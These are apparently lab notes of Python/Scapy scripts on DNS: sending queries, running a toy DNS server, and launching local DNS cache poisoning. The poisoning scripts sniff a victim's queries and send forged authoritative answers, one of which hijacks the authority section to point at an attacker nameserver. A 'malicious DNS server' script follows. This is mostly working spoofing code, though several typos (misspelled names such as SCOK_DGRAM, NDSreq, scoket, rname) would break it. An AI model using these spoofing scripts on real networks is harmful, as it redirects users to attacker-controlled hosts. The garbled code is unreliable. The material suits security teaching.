#### Send a DNS Query
#!/usr/bin/python3

from scapy.all import *

IPpkt = IP(dst="8.8.8.8")
UDPpkt = UDP(dport=53)  # DNS port 53

Qdsec = DNSQR(qname="www.syracuse.edu")
DNSpkt = DNS(id=100, qr=0, qdcount=1, qd=Qdsec)  # qr=0 sending a query
Querypkt = IPpkt / UDPpkt / DNSpkt
reply = sr1(Querypkt)  # send and receive 1
ls(reply[DNS])


### Write a Simple DNS Server
from scapy.all import *
from socket import AF_INET, SCOK_DGRAM, socket

sock = socket(AF_INET, SOCK_DGRAM)  # Datagram = UDP
sock.bind(("0.0.0.0", 1053))  # 0.0.0.0 = all interfaces

while True:
    request, addr = sock.recvfrom(4096)
    DNSreq = DNS(request)  # casts data to DNS format
    query = DNSreq.qd.qname
    print(query.decode("ascii"))

    Anssec = DNSRR(rrname=DNSreq.qd.qname, type="A", rdata="10.2.3.6", ttl=259200)
    NSsec1 = DNSRR(
        rrname="example.com", type="NS", rdata="ns1.example.com", ttl=259200
    )  # Authority Section1
    NSsec2 = DNSRR(
        rrname="example.com", type="NS", rdata="ns2.example.com", ttl=259200
    )  # Authority Section2
    Addsec1 = DNSRR(
        rrname="ns1.example.com", type="A", rdata="10.2.3.1", ttl=259200
    )  # Additional Section1
    Addsec2 = DNSRR(
        rrname="ns2.example.com", type="A", rdata="10.2.3.2", ttl=259200
    )  # Additional Section2
    DNSpkt = DNS(
        id=DNSreq.id,
        aa=1,
        rd=0,
        qr=1,
        qdcount=1,
        ancount=1,
        nscount=2,
        arcount=2,
        qd=NDSreq.qd,
        an=Anssec,
        ns=NSsec1 / NSsec2,
        ar=Addsec1 / Addsec2,
    )
    print(repr(DNSpkt))
    sock.sendto(bytes(DNSpkt), addr)

## Test the DNS Server
## dig @10.0.2.7 -p 1053 www.example.com


### Launch Local DNS Cache Poisoning Attack
#!/usr/bin/python3
from scapy.all import *


def spoof_dns(pkt):
    if DNS in pkt and "example.com" in pkt[DNS].qd.qname.decode("utf-8"):
        ip = IP(dst=pkt[IP].src, src=pkt[IP].dst)
        udp = UDP(dport=pkt[UDP].sport, sport=53)

        Anssec = DNSRR(
            rrname=pkt[DNS].qd.qname, type="A", rdata="1.2.3.4", ttl=259200
        )  # Answer section use the same name from captured packet

        dns = DNS(
            id=pkt[DNS].id, qd=pkt[DNS].qd, aa=1, qr=1, qdcount=1, ancount=1, an=Anssec
        )  # constructing dns packet qr=1:reply aa=1:authoritative

        spoofpkt = ip / udp / dns
        send(spoofpkt)


pkt = sniff(filter="udp and (src host 10.0.2.7 and dst port 53)", prn=spoof_dns)

## to clean DNS cache
## sudo rndc flush


#### Targeting the authority section


def spoof_dns(pkt):
    if DNS in pkt and "example.com" in pkt[DNS].qd.qname.decode("utf-8"):
        ip = IP(dst=pkt[IP].src, src=pkt[IP].dst)
        udp = UDP(dport=pkt[UDP].sport, sport=53)

        Anssec = DNSRR(
            rrname=pkt[DNS].qd.qname, type="A", rdata="10.0.2.8", ttl=259200
        )  # Answer section use the same name from captured packet

        NSsec = DNSRR(
            rname="example.com", type="NS", ttl=259200, rdata="ns.attacker32.com"
        )

        dns = DNS(
            id=pkt[DNS].id,
            qd=pkt[DNS].qd,
            aa=1,
            rd=0,
            qr=1,
            qdcount=1,
            ancount=1,
            nscount=1,
            an=Anssec,
            ns=NSsec,
        )  # constructing dns packet

        spoofpkt = ip / udp / dns
        send(spoofpkt)


pkt = sniff(filter="udp and (src host 10.0.2.7 and dst port 53)", prn=spoof_dns)


### Write a Malicious DNS Server

#!/usr/bin/python3
from scapy.all import *
from scoket import AF_INET, SOCK_DGRAM, socket

sock = socket(AF_INET, SOCK_DGRAM)
sock.bind(("0.0.0.0", 1053))

while True:
    request, addr = sock.recvfrom(4096)
    DNSreq = DNS(request)
    query = DNSreq.qd.qname
    print(query.decode("ascii"))

    Anssec = DNSRR(
        rrname=DNSreq.qd.qname, type="A", rdata="10.2.3.6", ttl=259200
    )  # Answer Section
    NSec1 = DNSRR(
        rrname="example.com", type="NS", rdata="ns1.example.com", ttl=259200
    )  # Authority Section = to tell the client what the nameserver is
    NSec2 = DNSRR(rrname="example.com", type="NS", rdata="ns2.example.com", ttl=259200)
    Addsec1 = DNSRR(
        rrname="ns1.example.com", type="A", rdata="10.2.3.1", ttl=259200
    )  # Additional Section
    Addsec2 = DNSRR(rrname="ns2.example.com", type="A", rdata="10.2.3.1", ttl=259200)
    DNSpkt = DNS(
        id=DNSreq.id,
        aa=1,
        rd=0,
        qr=1,
        qdcount=1,
        ancount=1,
        nscount=2,
        arcount=2,
        qd=DNSreq.qd,
        an=Anssec,
        ns=NSsec1 / NSsec2,
        ar=Addsec1 / Addsec2,
    )
    print(repr(DNSpkt))
    sock.sendto(bytes(DNSpkt), addr)
